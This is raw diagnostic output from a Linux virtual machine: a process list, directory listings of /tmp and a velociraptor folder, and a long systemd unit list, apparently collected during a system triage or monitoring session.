champus+    9638  0.0  0.0  21072  1696 ?        Sl   11:42   0:00 /snap/firefox/7177/usr/lib/firefox/crashhelper 9568 9 /tmp/ 11
champus+    9701  0.0  0.4 299784 24576 ?        S    11:42   0:00 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -ipcHandle 0 -signalPipe 1 -initialChannelId {54ef713b-a611-4e84-9f06-df63f5debaf4} -parentPid 9568 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 1 forkserver
champus+    9704  0.0  0.5 314180 36012 ?        Sl   11:42   0:00 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -parentBuildID 20251028100515 -prefsHandle 0:35969 -prefMapHandle 1:275119 -sandboxReporter 2 -chrootClient 3 -ipcHandle 4 -initialChannelId {232c0fd9-eff3-428d-9663-2763ef6a6ffb} -parentPid 9568 -crashReporter 5 -crashHelper 6 -appDir /snap/firefox/7177/usr/lib/firefox/browser 2 socket
champus+    9732  1.7  3.0 2547960 183704 ?      Sl   11:42   8:36 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:36141 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {2f719dbf-acd1-40e7-9c1f-45b26d269367} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 3 tab
champus+    9743  0.0  0.6 447228 39212 ?        Sl   11:42   0:00 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -parentBuildID 20251028100515 -prefsHandle 0:36141 -prefMapHandle 1:275119 -sandboxReporter 2 -chrootClient 3 -ipcHandle 4 -initialChannelId {83a6878e-195a-47e0-aa3f-fe4a5dfe3b7b} -parentPid 9568 -crashReporter 5 -crashHelper 6 -appDir /snap/firefox/7177/usr/lib/firefox/browser 4 rdd
champus+    9780  0.0  0.2 1765940 17792 ?       Sl   11:42   0:01 /usr/bin/snap userd
champus+    9938  0.0  1.3 2465008 81980 ?       Sl   11:42   0:01 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:45757 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {0e618765-94ab-4adb-96ee-e57c09db7d36} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 5 tab
champus+   10235  0.0  0.7 451848 44592 ?        Sl   11:42   0:00 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -parentBuildID 20251028100515 -sandboxingKind 0 -prefsHandle 0:46927 -prefMapHandle 1:275119 -sandboxReporter 2 -chrootClient 3 -ipcHandle 4 -initialChannelId {4c7ee706-7853-4c03-b832-7098687275bf} -parentPid 9568 -crashReporter 5 -crashHelper 6 -appDir /snap/firefox/7177/usr/lib/firefox/browser 6 utility
champus+   10244  1.2  9.9 3222128 603536 ?      Sl   11:42   6:10 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:43481 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {22da36fa-b041-4214-bca0-96970a908d65} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 7 tab
champus+   10451  0.2  1.2 2454436 77580 ?       Sl   11:42   1:08 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:43670 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {0846778f-6aeb-4339-8fc9-4ab5f998a29e} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 10 tab
champus+   10653  0.0  0.1 388688  7808 ?        Sl   11:43   0:00 /usr/libexec/gvfsd-network --spawner :1.19 /org/gtk/gvfs/exec_spaw/1
champus+   10667  0.0  0.1 316828  7808 ?        Sl   11:43   0:00 /usr/libexec/gvfsd-dnssd --spawner :1.19 /org/gtk/gvfs/exec_spaw/3
champus+   10741  0.0  1.0 2428568 65204 ?       Sl   11:47   0:27 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:43779 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {7824f062-f181-48fd-85a5-9646d4287f73} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 14 tab
champus+   10748  0.0  1.0 2428568 65296 ?       Sl   11:47   0:27 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:43779 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {31607e45-8b35-41da-9de7-799bfb0700ea} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 15 tab
champus+   10754  0.0  1.0 2428568 65088 ?       Sl   11:47   0:27 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:43779 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {3a17b899-5005-4e4a-82f2-292b77770c09} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 16 tab
root       10934  0.0  0.0      0     0 ?        I    11:50   0:04 [kworker/1:1-events]
root       23306  0.0  0.0      0     0 ?        I    16:23   0:00 [kworker/u4:2]
root       24156  0.0  0.0      0     0 ?        I    16:53   0:01 [kworker/0:1-events]
root       24945  0.0  0.0      0     0 ?        I    18:38   0:00 [kworker/u5:1-events_power_efficient]
root       24992  0.0  0.0      0     0 ?        I    18:45   0:00 [kworker/u6:3-events_unbound]
root       25287  0.0  0.0      0     0 ?        I    19:35   0:00 [kworker/u6:1-flush-8:0]
root       25479  0.0  0.0      0     0 ?        I    19:44   0:00 [kworker/u6:2-events_unbound]
root       25485  0.0  0.0      0     0 ?        I    19:44   0:00 [kworker/u5:0-events_unbound]
champus+   25558  0.3  1.0 3059024 65360 ?       Sl   19:48   0:02 gjs /usr/share/gnome-shell/extensions/ding@rastersoft.com/ding.js -E -P /usr/share/gnome-shell/extensions/ding@rastersoft.com -M 0 -D 0:0:1280:800:1:27:0:0:0:0
champus+   25620  0.0  0.3  35940 18688 ?        S    19:49   0:00 /usr/bin/python3 /usr/bin/gnome-terminal --wait
champus+   25621  0.0  0.4 307540 27136 ?        Sl   19:49   0:00 /usr/bin/gnome-terminal.real --wait
champus+   25624  0.6  0.7 890588 48360 ?        Ssl  19:49   0:04 /usr/libexec/gnome-terminal-server
champus+   25647  0.0  0.0  11268  5504 pts/0    Ss   19:49   0:00 bash
root       25715  0.0  0.0      0     0 ?        I    19:50   0:00 [kworker/u5:2-flush-8:0]
root       25736  0.0  0.1  14348  6144 pts/0    S+   19:51   0:00 sudo -i
root       25737  0.0  0.0  14348  2512 pts/1    Ss   19:51   0:00 sudo -i
root       25738  0.0  0.0  11396  5504 pts/1    S    19:51   0:00 -bash
root       25808  0.0  0.0      0     0 ?        I    19:53   0:00 [kworker/1:0]
root       25833  0.0  0.0      0     0 ?        I    19:55   0:00 [kworker/0:2-events]
root       25836  0.0  0.0      0     0 ?        I    19:55   0:00 [kworker/u5:3-writeback]
root       25860  0.0  0.0      0     0 ?        I<   19:59   0:00 [kworker/R-tls-s]
root       25906  0.0  0.0      0     0 ?        I    20:01   0:00 [kworker/0:0-events]
champus+   25992  2.8  0.5 398960 31332 ?        SNsl 20:02   0:00 /usr/libexec/tracker-extract-3
root       25997  0.0  0.0  11396  3828 pts/1    S+   20:02   0:00 -bash
root       26004  0.0  0.0  12672  3456 pts/1    R+   20:02   0:00 ps aux
--------------------------------- List files:
total 68
drwxrwxrwt 17 root      root      4096 Nov  6 19:48 .
drwxr-xr-x 20 root      root      4096 Nov  6 20:01 ..
drwxrwxrwt  2 root      root      4096 Nov  6 11:09 .font-unix
-rw-------  1 champuser champuser    0 Nov  6 11:09 gdm3-config-err-4Hw2lH
drwxrwxrwt  2 root      root      4096 Nov  6 11:09 .ICE-unix
drwx------  4 root      root      4096 Nov  6 11:42 snap-private-tmp
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-colord.service-hijiiC
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-ModemManager.service-pubDje
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-power-profiles-daemon.service-Msg1Aw
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-switcheroo-control.service-vc6JUV
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-systemd-logind.service-mRItdE
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-systemd-oomd.service-ZSLhw3
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-systemd-resolved.service-qTOjod
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-systemd-timesyncd.service-d7gdD4
drwx------  3 root      root      4096 Nov  6 11:09 systemd-private-b6b81c1a49fd49b8b330e415ecc249d8-upower.service-k0lchS
drwxrwxrwt  2 root      root      4096 Nov  6 11:09 .Test-unix
drwxrwxrwt  2 root      root      4096 Nov  6 11:09 .X11-unix
drwxrwxrwt  2 root      root      4096 Nov  6 11:09 .XIM-unix
total 12
drwxr-xr-x  3 root root 4096 Nov  1 13:49 .
drwxr-xr-x 20 root root 4096 Nov  6 20:01 ..
drwx------ 16 root root 4096 Oct  4 16:23 velociraptor
--------------------------------- List Update.custom
  UNIT                                                                                                     LOAD   ACTIVE SUB       DESCRIPTION
  proc-sys-fs-binfmt_misc.automount                                                                        loaded active running   Arbitrary Executable File Formats File System Automount Point
  sys-devices-pci0000:00-0000:00:05.0-0000:01:01.0-virtio2-host0-target0:0:0-0:0:0:0-block-sda-sda1.device loaded active plugged   QEMU_HARDDISK 1
  sys-devices-pci0000:00-0000:00:05.0-0000:01:01.0-virtio2-host0-target0:0:0-0:0:0:0-block-sda-sda2.device loaded active plugged   QEMU_HARDDISK EFI\x20System\x20Partition
  sys-devices-pci0000:00-0000:00:05.0-0000:01:01.0-virtio2-host0-target0:0:0-0:0:0:0-block-sda-sda3.device loaded active plugged   QEMU_HARDDISK 3
  sys-devices-pci0000:00-0000:00:05.0-0000:01:01.0-virtio2-host0-target0:0:0-0:0:0:0-block-sda.device      loaded active plugged   QEMU_HARDDISK
  sys-devices-pci0000:00-0000:00:12.0-virtio1-net-ens18.device                                             loaded active plugged   Virtio network device
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.0-tty-ttyS0.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.0/tty/ttyS0
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.1-tty-ttyS1.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.1/tty/ttyS1
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.10-tty-ttyS10.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.10/tty/ttyS10
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.11-tty-ttyS11.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.11/tty/ttyS11
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.12-tty-ttyS12.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.12/tty/ttyS12
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.13-tty-ttyS13.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.13/tty/ttyS13
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.14-tty-ttyS14.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.14/tty/ttyS14
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.15-tty-ttyS15.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.15/tty/ttyS15
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.16-tty-ttyS16.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.16/tty/ttyS16
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.17-tty-ttyS17.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.17/tty/ttyS17
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.18-tty-ttyS18.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.18/tty/ttyS18
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.19-tty-ttyS19.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.19/tty/ttyS19
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.2-tty-ttyS2.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.2/tty/ttyS2
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.20-tty-ttyS20.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.20/tty/ttyS20
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.21-tty-ttyS21.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.21/tty/ttyS21
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.22-tty-ttyS22.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.22/tty/ttyS22
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.23-tty-ttyS23.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.23/tty/ttyS23
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.24-tty-ttyS24.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.24/tty/ttyS24
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.25-tty-ttyS25.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.25/tty/ttyS25
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.26-tty-ttyS26.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.26/tty/ttyS26
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.27-tty-ttyS27.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.27/tty/ttyS27
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.28-tty-ttyS28.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.28/tty/ttyS28
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.29-tty-ttyS29.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.29/tty/ttyS29
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.3-tty-ttyS3.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.3/tty/ttyS3
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.30-tty-ttyS30.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.30/tty/ttyS30
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.31-tty-ttyS31.device                           loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.31/tty/ttyS31
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.4-tty-ttyS4.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.4/tty/ttyS4
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.5-tty-ttyS5.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.5/tty/ttyS5
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.6-tty-ttyS6.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.6/tty/ttyS6
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.7-tty-ttyS7.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.7/tty/ttyS7
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.8-tty-ttyS8.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.8/tty/ttyS8
  sys-devices-platform-serial8250-serial8250:0-serial8250:0.9-tty-ttyS9.device                             loaded active plugged   /sys/devices/platform/serial8250/serial8250:0/serial8250:0.9/tty/ttyS9
  sys-devices-virtual-block-loop0.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop0
  sys-devices-virtual-block-loop1.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop1
  sys-devices-virtual-block-loop10.device                                                                  loaded active plugged   /sys/devices/virtual/block/loop10
  sys-devices-virtual-block-loop11.device                                                                  loaded active plugged   /sys/devices/virtual/block/loop11
  sys-devices-virtual-block-loop12.device                                                                  loaded active plugged   /sys/devices/virtual/block/loop12
  sys-devices-virtual-block-loop13.device                                                                  loaded active plugged   /sys/devices/virtual/block/loop13
  sys-devices-virtual-block-loop2.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop2
  sys-devices-virtual-block-loop3.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop3
  sys-devices-virtual-block-loop4.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop4
  sys-devices-virtual-block-loop5.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop5
  sys-devices-virtual-block-loop6.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop6
  sys-devices-virtual-block-loop7.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop7
  sys-devices-virtual-block-loop8.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop8
  sys-devices-virtual-block-loop9.device                                                                   loaded active plugged   /sys/devices/virtual/block/loop9
  sys-devices-virtual-misc-rfkill.device                                                                   loaded active plugged   /sys/devices/virtual/misc/rfkill
  sys-devices-virtual-tty-ttyprintk.device                                                                 loaded active plugged   /sys/devices/virtual/tty/ttyprintk
  sys-module-configfs.device                                                                               loaded active plugged   /sys/module/configfs
  sys-module-fuse.device                                                                                   loaded active plugged   /sys/module/fuse
  sys-subsystem-net-devices-ens18.device                                                                   loaded active plugged   Virtio network device
  -.mount                                                                                                  loaded active mounted   Root Mount
  boot-efi.mount                                                                                           loaded active mounted   /boot/efi
  dev-hugepages.mount                                                                                      loaded active mounted   Huge Pages File System
  dev-mqueue.mount                                                                                         loaded active mounted   POSIX Message Queue File System
  proc-sys-fs-binfmt_misc.mount                                                                            loaded active mounted   Arbitrary Executable File Formats File System
  run-credentials-systemd\x2dsysusers.service.mount                                                        loaded active mounted   /run/credentials/systemd-sysusers.service
  run-snapd-ns-firefox.mnt.mount                                                                           loaded active mounted   /run/snapd/ns/firefox.mnt
  run-snapd-ns-snapd\x2ddesktop\x2dintegration.mnt.mount                                                   loaded active mounted   /run/snapd/ns/snapd-desktop-integration.mnt
  run-snapd-ns.mount                                                                                       loaded active mounted   /run/snapd/ns
  run-user-1000-doc.mount                                                                                  loaded active mounted   /run/user/1000/doc
  run-user-1000-gvfs.mount                                                                                 loaded active mounted   /run/user/1000/gvfs
  run-user-1000.mount                                                                                      loaded active mounted   /run/user/1000
  snap-bare-5.mount                                                                                        loaded active mounted   Mount unit for bare, revision 5
  snap-core22-2133.mount                                                                                   loaded active mounted   Mount unit for core22, revision 2133
  snap-core22-2139.mount                                                                                   loaded active mounted   Mount unit for core22, revision 2139
  snap-firefox-7084.mount                                                                                  loaded active mounted   Mount unit for firefox, revision 7084
  snap-firefox-7177.mount                                                                                  loaded active mounted   Mount unit for firefox, revision 7177
  snap-gnome\x2d42\x2d2204-202.mount                                                                       loaded active mounted   Mount unit for gnome-42-2204, revision 202
  snap-gnome\x2d42\x2d2204-226.mount                                                                       loaded active mounted   Mount unit for gnome-42-2204, revision 226
  snap-gtk\x2dcommon\x2dthemes-1535.mount                                                                  loaded active mounted   Mount unit for gtk-common-themes, revision 1535
  snap-snap\x2dstore-1113.mount                                                                            loaded active mounted   Mount unit for snap-store, revision 1113
  snap-snap\x2dstore-1216.mount                                                                            loaded active mounted   Mount unit for snap-store, revision 1216
  snap-snapd-25202.mount                                                                                   loaded active mounted   Mount unit for snapd, revision 25202
  snap-snapd-25577.mount                                                                                   loaded active mounted   Mount unit for snapd, revision 25577
  snap-snapd\x2ddesktop\x2dintegration-178.mount                                                           loaded active mounted   Mount unit for snapd-desktop-integration, revision 178
  snap-snapd\x2ddesktop\x2dintegration-315.mount                                                           loaded active mounted   Mount unit for snapd-desktop-integration, revision 315
  sys-fs-fuse-connections.mount                                                                            loaded active mounted   FUSE Control File System
  sys-kernel-config.mount                                                                                  loaded active mounted   Kernel Configuration File System
  sys-kernel-debug-tracing.mount                                                                           loaded active mounted   /sys/kernel/debug/tracing
  sys-kernel-debug.mount                                                                                   loaded active mounted   Kernel Debug File System
  sys-kernel-tracing.mount                                                                                 loaded active mounted   Kernel Trace File System
  acpid.path                                                                                               loaded active running   ACPI Events Check
  cups.path                                                                                                loaded active running   CUPS Scheduler
  systemd-ask-password-plymouth.path                                                                       loaded active waiting   Forward Password Requests to Plymouth Directory Watch
  systemd-ask-password-wall.path                                                                           loaded active waiting   Forward Password Requests to Wall Directory Watch
  whoopsie.path                                                                                            loaded active waiting   Start whoopsie on modification of the /var/crash directory
  init.scope                                                                                               loaded active running   System and Service Manager
  session-2.scope                                                                                          loaded active running   Session 2 of User champuser
  accounts-daemon.service                                                                                  loaded active running   Accounts Service
  acpid.service                                                                                            loaded active running   ACPI event daemon
  apparmor.service                                                                                         loaded active exited    Load AppArmor profiles
  apport.service                                                                                           loaded active exited    LSB: automatic crash report generation
  auditd.service                                                                                           loaded active running   Security Auditing Service
  avahi-daemon.service                                                                                     loaded active running   Avahi mDNS/DNS-SD Stack
  colord.service                                                                                           loaded active running   Manage, Install and Generate Color Profiles
  console-setup.service                                                                                    loaded active exited    Set console font and keymap
  cron.service                                                                                             loaded active running   Regular background program processing daemon
  cups-browsed.service                                                                                     loaded active running   Make remote CUPS printers available locally
  cups.service                                                                                             loaded active running   CUPS Scheduler
  dbus.service                                                                                             loaded active running   D-Bus System Message Bus
  gdm.service                                                                                              loaded active running   GNOME Display Manager
  irqbalance.service                                                                                       loaded active running   irqbalance daemon
  kerneloops.service                                                                                       loaded active running   Tool to automatically collect and submit kernel crash signatures
  keyboard-setup.service                                                                                   loaded active exited    Set the console keyboard layout
  kmod-static-nodes.service                                                                                loaded active exited    Create List of Static Device Nodes
  ModemManager.service                                                                                     loaded active running   Modem Manager
  networkd-dispatcher.service                                                                              loaded active running   Dispatcher daemon for systemd-networkd
  NetworkManager-wait-online.service                                                                       loaded active exited    Network Manager Wait Online
  NetworkManager.service                                                                                   loaded active running   Network Manager
  openvpn.service                                                                                          loaded active exited    OpenVPN service
  packagekit.service                                                                                       loaded active running   PackageKit Daemon
  plymouth-quit-wait.service                                                                               loaded active exited    Hold until boot process finishes up
  plymouth-read-write.service                                                                              loaded active exited    Tell Plymouth To Write Out Runtime Data
  plymouth-start.service                                                                                   loaded active exited    Show Plymouth Boot Screen
  podman-restart.service                                                                                   loaded active exited    Podman Start All Containers With Restart Policy Set To Always
  polkit.service                                                                                           loaded active running   Authorization Manager
  power-profiles-daemon.service                                                                            loaded active running   Power Profiles daemon
  rsyslog.service                                                                                          loaded active running   System Logging Service
  rtkit-daemon.service                                                                                     loaded active running   RealtimeKit Scheduling Policy Service
  setvtrgb.service                                                                                         loaded active exited    Set console scheme
  snapd.apparmor.service                                                                                   loaded active exited    Load AppArmor profiles managed internally by snapd
  snapd.seeded.service                                                                                     loaded active exited    Wait until snapd is fully seeded
  snapd.service                                                                                            loaded active running   Snap Daemon
  switcheroo-control.service                                                                               loaded active running   Switcheroo Control Proxy service
  systemd-binfmt.service                                                                                   loaded active exited    Set Up Additional Binary Formats
  systemd-fsck@dev-disk-by\x2duuid-4015\x2d7165.service                                                    loaded active exited    File System Check on /dev/disk/by-uuid/4015-7165
  systemd-journal-flush.service                                                                            loaded active exited    Flush Journal to Persistent Storage
  systemd-journald.service                                                                                 loaded active running   Journal Service
  systemd-logind.service                                                                                   loaded active running   User Login Management
  systemd-modules-load.service                                                                             loaded active exited    Load Kernel Modules
  systemd-oomd.service                                                                                     loaded active running   Userspace Out-Of-Memory (OOM) Killer
  systemd-random-seed.service                                                                              loaded active exited    Load/Save Random Seed
  systemd-remount-fs.service                                                                               loaded active exited    Remount Root and Kernel File Systems
  systemd-resolved.service                                                                                 loaded active running   Network Name Resolution
  systemd-sysctl.service                                                                                   loaded active exited    Apply Kernel Variables
  systemd-sysusers.service                                                                                 loaded active exited    Create System Users
  systemd-timesyncd.service                                                                                loaded active running   Network Time Synchronization
  systemd-tmpfiles-setup-dev.service                                                                       loaded active exited    Create Static Device Nodes in /dev
  systemd-tmpfiles-setup.service                                                                           loaded active exited    Create Volatile Files and Directories
  systemd-udev-trigger.service                                                                             loaded active exited    Coldplug All udev Devices
  systemd-udevd.service                                                                                    loaded active running   Rule-based Manager for Device Events and Files
  systemd-update-utmp.service                                                                              loaded active exited    Record System Boot/Shutdown in UTMP
  systemd-user-sessions.service                                                                            loaded active exited    Permit User Sessions
  udisks2.service                                                                                          loaded active running   Disk Manager
  ufw.service                                                                                              loaded active exited    Uncomplicated firewall
  unattended-upgrades.service                                                                              loaded active running   Unattended Upgrades Shutdown
  upower.service                                                                                           loaded active running   Daemon for power management
  user-runtime-dir@1000.service                                                                            loaded active exited    User Runtime Directory /run/user/1000
  user@1000.service                                                                                        loaded active running   User Manager for UID 1000
  velociraptor.service                                                                                     loaded active running   Velociraprot linux amd64
  wpa_supplicant.service                                                                                   loaded active running   WPA supplicant
  -.slice                                                                                                  loaded active active    Root Slice
  system-getty.slice                                                                                       loaded active active    Slice /system/getty
  system-modprobe.slice                                                                                    loaded active active    Slice /system/modprobe
  system-systemd\x2dfsck.slice                                                                             loaded active active    Slice /system/systemd-fsck
  system.slice                                                                                             loaded active active    System Slice
  user-1000.slice                                                                                          loaded active active    User Slice of UID 1000
  user.slice                                                                                               loaded active active    User and Session Slice
  acpid.socket                                                                                             loaded active running   ACPID Listen Socket
  avahi-daemon.socket                                                                                      loaded active running   Avahi mDNS/DNS-SD Stack Activation Socket
  cups.socket                                                                                              loaded active running   CUPS Scheduler
  dbus.socket                                                                                              loaded active running   D-Bus System Message Bus Socket
  podman.socket                                                                                            loaded active listening Podman API Socket
  snapd.socket                                                                                             loaded active running   Socket activation for snappy daemon
  syslog.socket                                                                                            loaded active running   Syslog Socket
  systemd-fsckd.socket                                                                                     loaded active listening fsck to fsckd communication Socket
  systemd-initctl.socket                                                                                   loaded active listening initctl Compatibility Named Pipe
  systemd-journald-audit.socket                                                                            loaded active running   Journal Audit Socket
  systemd-journald-dev-log.socket                                                                          loaded active running   Journal Socket (/dev/log)
  systemd-journald.socket                                                                                  loaded active running   Journal Socket
  systemd-rfkill.socket                                                                                    loaded active listening Load/Save RF Kill Switch Status /dev/rfkill Watch
  systemd-udevd-control.socket                                                                             loaded active running   udev Control Socket
  systemd-udevd-kernel.socket                                                                              loaded active running   udev Kernel Socket
  uuidd.socket                                                                                             loaded active listening UUID daemon activation socket
  swapfile.swap                                                                                            loaded active active    /swapfile
  basic.target                                                                                             loaded active active    Basic System
  cryptsetup.target                                                                                        loaded active active    Local Encrypted Volumes
  getty-pre.target                                                                                         loaded active active    Preparation for Logins
  getty.target                                                                                             loaded active active    Login Prompts
  graphical.target                                                                                         loaded active active    Graphical Interface
  local-fs-pre.target                                                                                      loaded active active    Preparation for Local File Systems
  local-fs.target                                                                                          loaded active active    Local File Systems
  multi-user.target                                                                                        loaded active active    Multi-User System
  network-online.target                                                                                    loaded active active    Network is Online
  network-pre.target                                                                                       loaded active active    Preparation for Network
  network.target                                                                                           loaded active active    Network
  nss-lookup.target                                                                                        loaded active active    Host and Network Name Lookups
  nss-user-lookup.target                                                                                   loaded active active    User and Group Name Lookups
  paths.target                                                                                             loaded active active    Path Units
  remote-fs.target                                                                                         loaded active active    Remote File Systems
